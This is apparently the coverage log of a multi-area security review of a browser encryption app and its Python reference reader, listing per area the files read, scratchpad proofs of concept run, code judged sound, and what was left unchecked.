Read in full: src/lib/password-policy.ts, src/lib/bip39.ts, src/lib/kdf-calibration.ts, src/components/dice-entropy-tool.tsx, src/components/seed-grid.tsx; head/tail and derivation notes of src/lib/eff-wordlist.ts (the 7,776 entries were not eyeballed word by word; it has a checksum gate, scripts/verify-wordlist.mjs, which I did not run). Followed into src/components/encryptor/use-encryptor-state.ts (generatePassword, generatePassphrase, generateKeyFile, handlePasswordChange / generated flag, runCalibration, handleInputTypeChange, handleSeedWordsChange, seedIncomplete / button gating), src/components/encryptor/shared.ts (charset and entropy constants), src/components/encryptor/secret-form.tsx (input pills, Argon2 slider bounds), src/lib/crypto-worker.ts (timeArgon2 / calibrate) and src/lib/crypto-client.ts (calibrateViaWorker). Grepped every crypto.getRandomValues / Math.random use in src/.

Checked and found sound (no finding): password and passphrase generators use correct Uint32 rejection sampling, with no modulo bias; PASSWORD_CHARSET has 91 distinct characters (verified by script), so the 208-bit and 90-bit figures are exact floors; there is no Math.random anywhere in src/ (the two hits are comments); salts, master keys, container ids, Shamir coefficients, key file and WebAuthn challenges all come straight from the CSPRNG; the BIP-39 checksum math, bit packing and word-count set are correct for all five lengths; NFKD plus lowercase is applied before lookup; the dice tool's bits-per-roll arithmetic, roll validation and manual-count bounds are correct and I found no way to inflate the total; the `generated` flag is cleared on every user edit path (handlePasswordChange), so a typed password cannot inherit the generated exemption; calibration output is bounded to 19-128 MiB with the UI time cost at 2 or more and is re-validated by validateKdfParams, so a coarse or manipulated clock cannot push parameters below the write floor.

Ran: one small node script at <scratchpad>/entropy/poc.mjs that copies the pure seed-grid text functions and checks charset uniqueness. Did not run Playwright or the npm suites, so findings 1 and 2 are traced through code and reproduced at the pure-function level only, not in a browser. Did not review the v1/v2 crypto cores beyond their randomness call sites (other areas).

### state-secrets

Read in full: src/components/encryptor/use-encryptor-state.ts (all 4325 lines) and src/components/encryptor/context.tsx. Followed calls into shared.ts (triggerDownload, lock/clipboard constants), hooks/use-toast.ts (toast identity is stable, so the lock effect does not re-arm on every render), secret-form.tsx (pill and Stop wiring), shares-dialog.tsx (close handling), dice-entropy-tool.tsx and audio-stego-tool.tsx (their own wipe/lock handling), seed-grid.tsx (seedWordsFromText). Grepped src/ and public/ for localStorage, sessionStorage, IndexedDB, history, URL, cookies and console calls.

Checked and found sound:
- Persistence: the only browser-storage write is the guide on/off flag (keymaker.guided). Nothing secret goes to the URL, history, storage or console.
- clearSensitiveState and hasSecretsToLock cover the same set of secrets (password, text, seed cells, file, key file, shares, rehearsal input and password, paper vault, pending streamed decrypt, decrypted QR words).
- The idle lock cannot fire mid-operation (isLoadingRef), fires once per idle period, and has wall-clock catch-up on return from hidden plus a pagehide lock.
- I found no path that leaves isLoading stuck true, which would disable the lock.
- Clipboard: the overwrite is armed on copy, retried when the browser refuses it, and cleared on wipe and lock. All copy sites go through handleCopy.
- Input, key-file and PRF buffers are erased in processData's finally. Decrypted plaintext is zeroed on success and on stale exits. Blob URLs are revoked immediately.
- Error messages are typed (KeymakerError) or generic and carry no secret material.

Not done: no browser reproduction and no test suites were run; every finding is from a code trace. Not read line by line: recovery-tab.tsx, camera-scan.tsx, workspace-tab.tsx, guide.tsx, layout.tsx's update script, and the worker side of crypto-client (whether the worker erases what it holds is another area's question). Inherent limits already documented in code and ROADMAP 2.6 are not reported: clipboard history managers, the clipboard overwrite needing document focus, and immutable JS strings for passwords.

### state-logic

Read src/components/encryptor/use-encryptor-state.ts in full (all 4325 lines). Followed calls into: src/components/encryptor/secret-form.tsx (input pills, Enter-key submit, process/Stop/Wipe buttons), src/components/encryptor/shares-dialog.tsx (full), src/components/encryptor/shared.ts (fileLimits, pickerLimit, containerFromTextFile, base64ToUint8Array), src/lib/access-policy.ts (full), src/lib/backup-workflow.ts (reducer and steps), src/lib/crypto-client.ts (cancelAllCryptoWork, post, openedFileHeld, discardOpenedFile), src/lib/keym-v2.ts (dearmorKeym2/fromBase64Url), src/lib/password-policy.ts (meetsPasswordPolicy), src/components/seed-grid.tsx (seedWordsFromText). Grepped SECURITY-AUDIT.md, docs/reports/REVIEW-2026-10-22.md, REVIEW-2026-11-10.md, PQC-AUDIT-2026-12-03.md and docs/ROADMAP.md for each candidate.

Nothing was executed: no test suites and no PoC. Every finding is from code tracing only, none reproduced in a browser.

Checked and found sound (no finding): the opSeq staleness guard on every post-await path of processData and savePendingFile; reentrancy (button, Enter key, double submit); the streamed encrypt/decrypt commit points and their finally blocks (committingRef is always reset, uncommitted targets aborted); phase-1/phase-2 streamed decrypt session handling; the auto-lock gates (isLoadingRef, pagehide, visibility) and what the lock spares; key-file handling (unticking clears the file, so policy and worker request agree); share threshold/count clamping against the policy sent to the worker; size limits (encrypt/decryptOpen/verify versus the stream thresholds, no off-by-one found); verify-only and rehearsal results (both go stale-safe, the 'verified' workflow event requires a digest match); password-policy bypass via the 'generated' flag (no external writer of password leaves it set with a typed password); buffer handoff to the worker in the text-decrypt path.

Not covered: the worker itself (crypto-worker.ts), save-target.ts internals, recovery-tab.tsx, guide.tsx and workspace-tab.tsx beyond grep, the audio tool, and whether a worker crash leaves isLoading stuck (depends on crypto-client error handling I did not read in full). Items already recorded elsewhere and not re-reported: file-mode backup exists only in one auto-download (October 2.2), QR scan silently cancelling a running derivation (October 3.35), reseal offer surviving a pill switch (October 3.32), paper vault unmounted right after window.print() (November P2), async paste race in handleTextSecretChange (October 2.7).

### encryptor-ui

Read in full: src/lib/save-target.ts, src/lib/backup-workflow.ts, src/components/encryptor/shared.ts, shared-ui.tsx, shares-dialog.tsx, recovery-kit-dialog.tsx, recovery-tab.tsx, workflow-steps.tsx, workspace-tab.tsx, secret-form.tsx (all 2096 lines), and the body of encryptor-tool.tsx. guide.tsx was only grepped for link/injection sinks, not read line by line. Because the handlers the area's UI calls live in src/components/encryptor/use-encryptor-state.ts, I also read most of it: lines 386-2260 (state, clipboard, lock, wipe, mode/input switching, QR routing, file picker, generators), 2256-3575 (processData, streamed save/decrypt, savePendingFile, button gating) and 3590-4160 (exports, steps, rehearsal, printout check). Followed calls into src/lib/keym-v2.ts (buildKdfInput, slotSecretFor), src/lib/crypto-client.ts (encryptFileViaWorker write ordering), src/lib/keym-v2-paper.ts (part sizing against the 64 KiB text cap) and reference/keym2.py (key-file None handling).

Checked and found sound: the File System Access path (commit only on close, abort on every failure/stale exit, no handle.remove, sequential acknowledged writes, success shown only after commit resolves, plaintext chunks zeroed after write); filename validation (the invisible characters in the regex really are U+202A-202E and U+2066-2069); text/paste size gates (max-size Text secret with padding and shares still fits the 64 KiB decrypt cap as armor and as paper parts); non-UTF-8 decrypt handling; verify/saved-copy evidence (digest-compared before 'done'); receipt and access-rule strings (derived from the same policy the worker request uses); no dangerouslySetInnerHTML or HTML sinks in the area (only src/app/layout.tsx has one, outside this area); external links carry rel=noopener.

Not run: no browser PoC (traces are by code reading only); the Python reference could not be run here (argon2 module missing) and I did not install anything. No test suites were run. Not assessed: triggerDownload's synchronous URL.revokeObjectURL on Safari/Firefox (no WebKit/Firefox binary; CI covers those projects), window.print() timing on mobile, and anything inside paper-vault, camera-scan, seed-grid, inspector, crypto worker or the audio tool.

Findings 2-5 are already recorded in earlier reviews and are still present in the code; finding 1 is not in any prior document I searched (SECURITY-AUDIT.md, the three review reports, PQC audit, ROADMAP).

### other-ui

Read in full: src/lib/seal-verdict.ts, src/lib/verify-evidence.ts, src/lib/detail-level.ts, src/components/sealed-status.tsx, src/components/container-inspector.tsx, src/components/inheritance-plan.tsx, src/components/command-bar.tsx, src/app/page.tsx, src/app/verify/page.tsx. Followed into: public/sw.js (whole file), scripts/apply-csp-hashes.mjs and scripts/csp-egress-gate.mjs (the build-time twin of the verdict), src/app/layout.tsx CSP line, src/lib/keym-v2.ts (parseKeym2CoreHeader, parseKeym2Head, parseKeym2Slot, keym2UnlockCost, describeUnlockCost, inspectKeym2, armor/dearmor, peek constant), and the parts of src/components/encryptor/use-encryptor-state.ts that feed the inspector peek and the verify-evidence record. docs-guide.tsx (695 lines of static prose) was only grepped for raw-HTML sinks and security claims, not read line by line; it has no dangerouslySetInnerHTML and its only dynamic href is a fixed chapter id.

Ran: two small proofs of concept under <scratchpad>/other-ui/ (poc.mjs drives isSealed directly; peek.mjs replicates the armored-peek slice arithmetic). No browser run and no test suites were executed, so findings 1 and 3 are from code tracing only.

Found nothing in: rendering of attacker-controlled strings (every inspector label is built from fixed strings and bounds-checked numbers, React escapes all of it, the CSP directives shown are text nodes); command-bar (only echoes the user's own query); inheritance-plan (reads the same access policy the worker request uses); verify-evidence (record is taken before any await, files compared by identity, digest compared only against the page's own created backup); /verify page (static, build-time constants only, external links carry rel=noopener, hard-coded 'KEYM v3' matches KEYM2_VERSION). Hostile-header parsing in the inspector is exception-safe (everything inside try/catch, slot loop bounded by the 1024-byte peek).

Already recorded and not re-reported: stale 'v2 and v3 only' text in the inspector's legacy branch and docs-guide.tsx:671 'The container is not padded' (REVIEW-2026-10-22 line 118, still present).

### sw-csp

Read in full: public/sw.js, src/app/layout.tsx, next.config.js, scripts/apply-csp-hashes.mjs, scripts/csp-egress-gate.mjs, scripts/apply-build-id.mjs, scripts/deploy-base-path.cjs, public/manifest.json, tests/browser/sw-cache-isolation.spec.ts, src/lib/seal-verdict.ts, and the verification half of src/components/sealed-status.tsx (lines 1-260). Read in part: scripts/sw-precache-test.mjs, src/lib/crypto-client.ts (worker spawn), .github/workflows/deploy.yml, the CSP section of docs/HOW-IT-WORKS.md and the README guarantee table. Not read: tests/browser/sw-update.spec.ts and frame-guard.spec.ts.

Ran: one PoC, <scratchpad>/sw-csp/poc.mjs, which loads the real public/sw.js into a node:vm stub (the same technique as scripts/sw-precache-test.mjs) and drives the fetch and activate handlers. Findings 1, 2 and 4 are reproduced there. No production build was made (out/ does not exist), so nothing was checked in a browser: the position of the CSP meta relative to Next's emitted script tags, the real precache list, and the browser-level behaviour of findings 3 and 5 are unverified.

Checked and dropped because they are already recorded accurately: no frame-ancestors (SECURITY-AUDIT W-M1, JS frame guard in place); meta CSP not reaching workers, navigation/WebRTC/img-src 'self' egress (README guarantee table, HOW-IT-WORKS 'What the CSP does not do', SEALED_CLAIM); sealed check being consistency rather than authenticity (PQC audit N-9/N-10); no hash verification in the worker at install (N-10). Looked for and found no defect in: the script-src allow-list and hash logic, the egress gate, BASE derivation from self.location, cache: 'reload' on the shell, ownMatch isolation, the SKIP_WAITING scope check against a sibling path prefix, manifest scope, and deploy-base-path parsing. One thing noted but not reported as a finding: apply-build-id.mjs excludes sw.js from the build-id hash, so a release that changes only sw.js reuses the cache name; I traced the update flow and it still works.

### release-supply

Read in full: .github/workflows/release.yml, deploy.yml, browser.yml, crypto-regression.yml; ci.yml's trigger/inputs, the `reproducible`, `reproducible-elsewhere` and compare jobs, plus every `${{ }}` interpolation, `uses:`, permissions and install line in ci.yml and conformance.yml (the long list of `npm run test:*` steps in ci.yml was scanned, not read line by line); scripts/sign-manifest.mjs, verify-manifest.mjs, build-manifest.mjs, verify-reproducible.mjs, check-reproduced-manifest.mjs, build-recovery-kit.mjs, release-notes.mjs; docs/VERIFYING.md; package.json; next.config.js (build id / release label); .github/dependabot.yml (head).

Ran: (1) a proof of concept of the VERIFYING.md mirror recipe against a local malicious origin (scratch dir <scratchpad>/release-supply) - reproduced finding 1. (2) A lockfile scan of package-lock.json: 265 packages, lockfileVersion 3, every entry resolved from registry.npmjs.org with a sha512 integrity, no git/http/link entries; only two packages declare install scripts: esbuild@0.28.2 (dev) and fsevents@2.3.2 (optional, macOS only). (3) `npm audit --omit=dev`: 2 advisories - sharp <=0.35.5-rc.1 (high, libheif/librsvg; locked at 0.35.3) and baseline-browser-mapping (moderate, DoS on invalid input). Both are build-time only (Next toolchain), process only repo-owned inputs, and are not shipped to the browser; already recorded in docs/reports/REVIEW-2026-11-10.md section 3 ("No npm advisory gate"), so not listed as a finding.

Checked and found sound (no finding): no pull_request_target anywhere; workflow-level `permissions: {}` in all six workflows with per-job grants; every action pinned to a commit SHA; no attacker-influenced `${{ }}` reaches a `run:` body (tag name, ref, repo and sha all arrive through `env`; the only inline interpolations are static matrix values and `needs.engine.result`); the OIDC-holding sign jobs install with `--ignore-scripts`, are gated on `refs/heads/main` (deploy) or `ref_type == tag` plus preflight's tag/annotated/on-main/version checks (release), and verify files-vs-manifest and cross-runner reproduction before signing; the publish job installs nothing and refuses to replace an existing asset with different bytes. verify-manifest.mjs: manifest entries with `../` or absolute paths end up as "missing" (never read), extra files are reported as unsigned, missing files fail, only 64-hex SHA-256 lines parse, the identity regex is escaped and anchored and re-compared as a plain string, and DSSE attestation bundles are refused by shape. check-reproduced-manifest.mjs compares bytes and requires at least 2 legs.

Not done: node_modules is not installed in this container, so I did not run verify-manifest.mjs against a real Sigstore bundle or confirm @sigstore/verify internals (option name `certificateIdentityURI`, messageSignature precedence in bundle parsing) beyond what the script comments and its test claim. I did not run the full test suites or a build. Repository settings (branch protection, tag rulesets, Pages environment policy) are not visible from the tree. I could not confirm how the pinned actions/checkout revision handles annotated tags with fetch-depth 0 (affects only whether the changelog section appears).

### pq-signature

Read in full: scripts/verify-pq-signature.mjs, scripts/pq-statement.mjs, reference/pq_statement.py, docs/PQ-SIGNING-RUNBOOK.md, docs/reports/PQC-AUDIT-2026-12-03.md, and sections 9 to 11 of docs/PQ-RELEASE-SIGNATURE.md (sections 1 to 8 are superseded by 10 and 11 and were not read line by line). Also read the Package and verify steps of .github/workflows/release.yml.

Ran, all under <scratchpad>/pq-signature/poc with copies of the two scripts (the repository has no node_modules, so sigstore 5.0.1 and @noble/post-quantum 0.7.1 were installed there):
- A proof of concept for finding 1, with a freshly generated SLH-DSA-SHA2-256s key and a stub for the Sigstore step.
- A differential fuzz of the TypeScript and Python statement readers: 4,013 mutated statements, 129 accepted by both, 0 disagreements.
- A read of the installed sigstore 5.0.1 and @sigstore/verify source. verify() returns the signer, the identity is matched as a regular expression (so the anchoring and escaping in sigstorePolicy are needed and correct), the issuer is compared exactly, and a message-signature bundle is checked against the supplied bytes.

Checked and found sound: strict DER and PEM parsing (one encoding per key, so one fingerprint), OID and parameter-set refusal, signature length check, the fingerprint as a required argument, step ordering (no statement field is reported before the signature passes), tag and repository comparison, DSSE bundle refusal, and terminal-escape sanitising of output.

Not done: the existing test suites were not run (no node_modules in the repository). The real Sigstore network path was not exercised end to end. No OpenSSL 3.5 was available, so the runbook's OpenSSL commands were not executed. The PQC audit's P0-5 text is out of date in one respect: the verifier now does take an expected fingerprint and does check the Sigstore bundle. That is a note, not a finding.

### python-ref

Read in full: reference/keym2.py lines 1-3836 (constants, header/slot parsing, KDF, wrap, v3 slot-table MAC, Shamir and both share records, payload/chunking, v4 padding, slot mutation, armor, KMPART1/KMPART2, self-extract, KAUD audio carrier, detect, inspect) and 6512-7374 (open_private, argv warnings, password prompt, unwrap_container, the whole CLI). Not read: the self-test body (3837-6511). Read docs/FORMAT-V2-DESIGN.md §4.1-§4.5, §6 and §7-§7.1 and compared the reader against them; spot-checked src/lib/keym-v2.ts (slotSecretFor, buildKdfInput) and keym-v2-paper.ts for parity. Grepped SECURITY-AUDIT.md, both REVIEW reports, the PQC audit and ROADMAP.md for each issue.

Ran: proofs of concept under <scratchpad>/python-ref/ against the unmodified script, in a venv with the pinned requirements (cryptography 50.0.2, argon2-cffi 25.1.0, Python 3.13). Every finding below was reproduced except where its evidence says otherwise. No repository file was touched and no test suite was run.

Checked and found sound (no finding):
- KDF bounds and the slot_type/KDF pairing are enforced in parse_slot before any derivation, per slot.
- Nothing is written or returned before the final chunk authenticates.
- Chunk-0 confirmation of a candidate master key, the v3 MAC report on read and refusal on write.
- Shamir index, threshold, set-id and duplicate rules; base32 padding bits; armor strictness and the IGNORABLE set.
- KAUD length check before allocation.
- open_private's symlink, FIFO and foreign-owner refusals.
- Leading zeros in KMPART counts are accepted contrary to §7.1's wording, but the TypeScript regex accepts them too and nothing follows from it.

Not covered: Windows and macOS behaviour (reasoned about only), reference/keym.py, crosstest2.py and recovery_test.py. Already recorded elsewhere and not re-reported: the 1,024-character/NUL password divergence (October 2.6), padded armor accepted here and refused by the TypeScript, argon2 imported at module scope (October 3.51).

### ts-py-divergence

Area: ts-py-divergence (src/lib/keym-v2.ts + keym-text.ts, keym-v2-paper.ts, keym-v2-shamir.ts vs reference/keym2.py). Read-only on the repo; all PoCs under <scratchpad>/ts-py-divergence/ (a git-archive copy of HEAD with npm ci, a venv with argon2-cffi + cryptography, an esbuild-bundled harness h.mjs driving the real TypeScript, and t1.py..t4.py, nfc.py, nfc.mjs, mem.py).

READ IN FULL: src/lib/keym-text.ts, src/lib/keym-v2-paper.ts, src/lib/keym-v2-shamir.ts. READ MOSTLY: src/lib/keym-v2.ts lines ~440-3428 (parser, KDF input, unwrap walk, writers, addShamir/addPasskey, decrypt/stream, armor, inspect); reference/keym2.py lines 400-3365, 3649-3731, 6505-7374 (format, KDF, slots, shares, paper, armor, CLI). READ PARTIALLY: src/lib/keymaker-crypto.ts (KDF limits, validateKdfParams, validatePassword), src/components/encryptor/shared.ts (containerFromTextFile, parseShareLines), src/lib/keym-v2-selfextract.ts (only the password normalisation line).

RAN (both implementations on the same inputs): (1) Argon2id over 362 odd (t,m,p) combinations including m<8p and non-multiple-of-4p memory: 0 differences. (2) 21,000 fuzzed armor / paper-part / share / combine inputs including '=' padding, mixed alphabets, ignorable and near-ignorable characters, case folding: 0 verdict differences. (3) IGNORABLE code-point sets dumped from both and compared: identical. (4) KDF-input byte comparison over crafted passwords (NFC/NFD, astral, lone surrogates, empty). (5) NFC sweep of all code points with canonical compositions across the two runtimes' Unicode versions, then an end-to-end encrypt-in-one / decrypt-in-other reproduction. (6) keym2.py decrypt peak memory (about 4x container size; already documented in docs/RECOVERY.md, not reported).

CONSISTENT BY READING (no finding): slot count/type/KDF pairing tables and bounds, integer widths, slot walk order, unknown flags/versions, trailing bytes, v3 slot-table HMAC, v4 Padme unpad, chunk nonce/final-flag layout, empty payload, empty key file handling, Shamir constants (k 2..16, n<=16), share set-id checks.

One divergence seen and judged too small to report: containerFromTextFile in shared.ts uses JS trim() (does not strip a leading U+0085) where keym2.py's detect strips IGNORABLE.

NOT COVERED: keym2.py self-test body (lines ~3837-6505), audio carrier, the embedded self-extract page JavaScript beyond one line, UI components other than the two helpers above, v1 format. The repo's own suites (test:conformance2 etc.) were not run. Prior reviews grepped for each finding: SECURITY-AUDIT.md, docs/reports/REVIEW-2026-10-22.md, REVIEW-2026-11-10.md, PQC-AUDIT-2026-12-03.md, docs/ROADMAP.md.

### crypto-design

Read in full: src/lib/keym-v2.ts (all 3428 lines), docs/FORMAT-V3-DESIGN.md, docs/FORMAT-V4-DESIGN.md §2-§7, docs/FORMAT-V2-DESIGN.md §4 intro, §4.3, §4.4 (walk/confirmation rules), §4.5, §5.2, §5.3, §6, §7.2, §8, docs/HOW-IT-WORKS.md §2-§7 and §10, SECURITY.md limits, README claims about the slot table. Followed calls into src/lib/keymaker-crypto.ts (validateKdfParams, KDF_LIMITS, describeWeakKdf, writeMode), src/lib/keym-v2-selfextract.ts (embedded reader and subset check), the passkey call sites in use-encryptor-state.ts / crypto-client.ts, and reference/keym2.py slot mutation (add_slot, add_shamir_slot, remove_slot, rewrap_slot, require_authentic_slot_table) and its CLI subcommands. Grepped SECURITY-AUDIT.md, the three reviews, the PQC audit and ROADMAP for rollback / commitment / partitioning / HOW-IT-WORKS.

Ran: one PoC against reference/keym2.py (<scratchpad>/crypto-design/rollback.py, with argon2-cffi installed into a scratch directory only). No repository file was touched; no test suites were run.

Checked and found sound (no finding): key hierarchy and info/context strings (payload vs wrap vs K_table vs PRF salt vs the four slot-input contexts are all distinct); constant wrap nonce (every slot salt, including the passkey salt chosen in the UI, is fresh CSPRNG per write, and the wrap nonce 0xFF is outside the payload nonce space); no code path re-seals a payload under an existing master key, so enrolment/re-wrap never reuses a (key, nonce); version, cipher, flags and container_id are in both AADs so v4->v3 / v3->v2 relabelling fails; KDF parameters are in the slot AAD so they cannot be downgraded without the secret; KDF/slot-type pairing is enforced before any KDF; Argon2id/PBKDF2 write floors (19 MiB, t>=2; 600k) match the spec and the write-policy opt-out is not reachable from the app; the `explicit` pinned-randomness parameters are not forwarded by any app caller; final-flag truncation rule, chunk geometry, v4 length-prefix / padded_len / zero-padding checks; v3 MAC is verified by all three readers (app, keym2.py, self-extracting page) and enrolment refuses on a failed MAC; candidate master keys are confirmed against chunk 0 in the TS reader and enrolment paths.

Not covered: Shamir field arithmetic and share encoding, paper parts, WebAuthn specifics, UI wording, the worker protocol, and the bulk of keym2.py outside slot mutation (other areas). The partitioning-oracle and self-extract findings are analysis only, not reproduced. The rollback finding was reproduced on the Python reference; the TypeScript reader computes the same MAC by construction (byte-parity gate) but was not separately executed.

### tools-scripts

Read in full: scripts/static-server.mjs, reference/bridge.mjs, reference/bridge.mts, scripts/verify-wordlist.mjs, scripts/generate-wordlist.mjs, scripts/check-argon2-blob.mjs, scripts/build-crypto-worker.mjs, docs/RECOVERY.md, docs/WALKTHROUGH.md, README.md (all 909 lines), plus the parts of reference/keym2.py and reference/keym.py that the documented commands exercise (open_private, resolve_password, warn_argv_secrets, main/CLI dispatch) and next.config / package.json build chain. scripts/keym2-dispatch.mts read to ~line 520 of 926 (it is a test file; the remainder was not read line by line).

Ran: keym2.py encrypt/inspect/decrypt on binary, armored and BOM-prefixed text forms (documented commands behave as RECOVERY/WALKTHROUGH say; --armor on a binary gives a clear error; text form auto-detected without --armor); a PoC for the held-descriptor issue (scratchpad <scratchpad>/tools-scripts/heldfd.py); keym2.py/keym.py with argon2-cffi absent. Did not run the full suites or a browser build (no out/ present).

Looked at and found nothing reportable: static-server.mjs path handling (join+prefix check stops ../ and encoded traversal, NUL bytes fall into the stat catch, redirects use only the fixed BASE so no open redirect, binds 127.0.0.1; it does not realpath so a symlink placed inside the served dir would be followed, and an unreadable file would raise an unhandled stream error, but it only ever serves the project's own build output to the local test suite). bridge.mts/bridge.mjs are conformance-only: secrets on argv, fixed .bridge.build.mjs output path (would race only if two suites ran concurrently in one checkout), and decrypt2 mapping crashes and refusals to the same exit code are test-harness properties, not user-facing defects. generate-wordlist.mjs pins archives by sha256 and requires three-way agreement; verify-wordlist.mjs re-derives the EFF digest; check-argon2-blob.mjs pins the wasm and checks the worker and exactly one page chunk carry it (it does not prove no second module is present, generic hardening only). README numeric claims checked (208 bits / 90 bits arithmetic, 0600 on --out, argv warnings) and match the code except as reported.

Not covered: the service-worker, CSP pipeline, signing/verification scripts and the crypto core itself (other areas); docs/VERIFYING.md commands.

### input-surfaces

Tree at acc63e8. Read-only; nothing was executed against the app (all findings are from code reading, none reproduced in a browser).

Sink sweep over src/ and public/ (grep, then each hit read in context):
- dangerouslySetInnerHTML / innerHTML / document.write / eval / new Function: one hit, the static inline SW-registration + frame-hiding script in src/app/layout.tsx (only interpolates build-time BASE). No attacker data reaches it. All container/share/QR/WAV-derived strings are rendered as React text or textarea values.
- postMessage/onmessage: public/sw.js (WHICH_CACHE, SKIP_WAITING with scope check), sealed-status.tsx MessageChannel, crypto-client/crypto-worker (page<->own worker only). No window message listener exists. Nothing found.
- window.open / location: two static same-origin/static-repo targets only. No URL fragment/query is read anywhere in src/.
- URL.createObjectURL/revoke and a[download]: shared.ts triggerDownload (revokes synchronously after click), self-extract-export.tsx (same), audio-stego-tool.tsx (1 s delay), self-extract page (revoked in forget()). Download names are constants or derived from the user's own picked File.name, which validateAndSanitizeFile screens for separators/control/bidi characters; no name is taken from container contents. The synchronous revoke was not reported: I could not show a failure and the browser suites cover downloads.
- navigator.clipboard: all writes in use-encryptor-state.ts (copy, 60 s unconditional clear, retry on focus, clear on wipe). No readText. Nothing new beyond what the code comments already accept.
- localStorage/sessionStorage/indexedDB: one key (guide on/off). No secrets.
- fetch/XHR/WebSocket/sendBeacon/EventSource/importScripts: only fetch inside public/sw.js for same-origin GETs. Read the fetch/install/activate handlers in full; nothing found.
- console.*: two static bip39 wordlist self-check messages. No secrets.
- JSON.parse: none in src/ or public/.
- RegExp on untrusted input: reviewed every regex in src/ (keym-text, keym-v2-paper PART_RE/PART2_RE, camera-progress, detail-level, shared.ts, seed-grid, dice tool, sealed-status manifest parser). All are anchored/linear; paper-part counts are capped at 4 digits so the "missing parts" loops are bounded. No catastrophic backtracking found.
- File reads without limits: handleFileChange enforces per-kind caps before any read; text paste gates (MAX_TEXT_ARMOR_CHARS / MAX_TEXT_PLAINTEXT_BYTES / MAX_BASE64_INPUT_CHARS) precede decoding; audio carrier capped at MAX_PLAINTEXT_SIZE and decoded sample count capped. QR images go through createImageBitmap with no pixel cap before downscale (local self-DoS only, not reported). The audio tool's secret file has no size check before arrayBuffer() (the capacity check after sealing refuses it; self-DoS only, not reported).
- Drag-and-drop: FileSelector handlers in shared-ui.tsx and secret-form.tsx read in full (see finding 2).
- Read in full: src/lib/audio-stego.ts, qr-decode.ts (to decodeQrImages), keym-text.ts, camera-progress.ts, keym-v2-paper.ts (decode side), save-target.ts, seal-verdict.ts, detail-level.ts; src/components/camera-scan.tsx, self-extract-export.tsx, audio-stego-tool.tsx (logic, not all JSX), sealed-status.tsx (verify logic); the embedded decryptor and page template in keym-v2-selfextract.ts (container is embedded as base64url inside comment sentinels, version/date are HTML-escaped; no injection path); public/sw.js.
- Read in part only: use-encryptor-state.ts (the handlers behind each sink: text gate, QR routing, file picker, clipboard, decrypt input decoding, downloads, printout check, command palette); not the whole 4,300 lines. Not read: container-inspector.tsx, paper-vault.tsx, inheritance-plan.tsx, verify/page.tsx beyond their href/src hits, crypto-client.ts/crypto-worker.ts beyond their message sites, and the crypto core (other areas).

Prior reviews grepped for each finding (SECURITY-AUDIT.md, the three docs/reports reviews, docs/ROADMAP.md). Only finding 2 overlaps a recorded item.
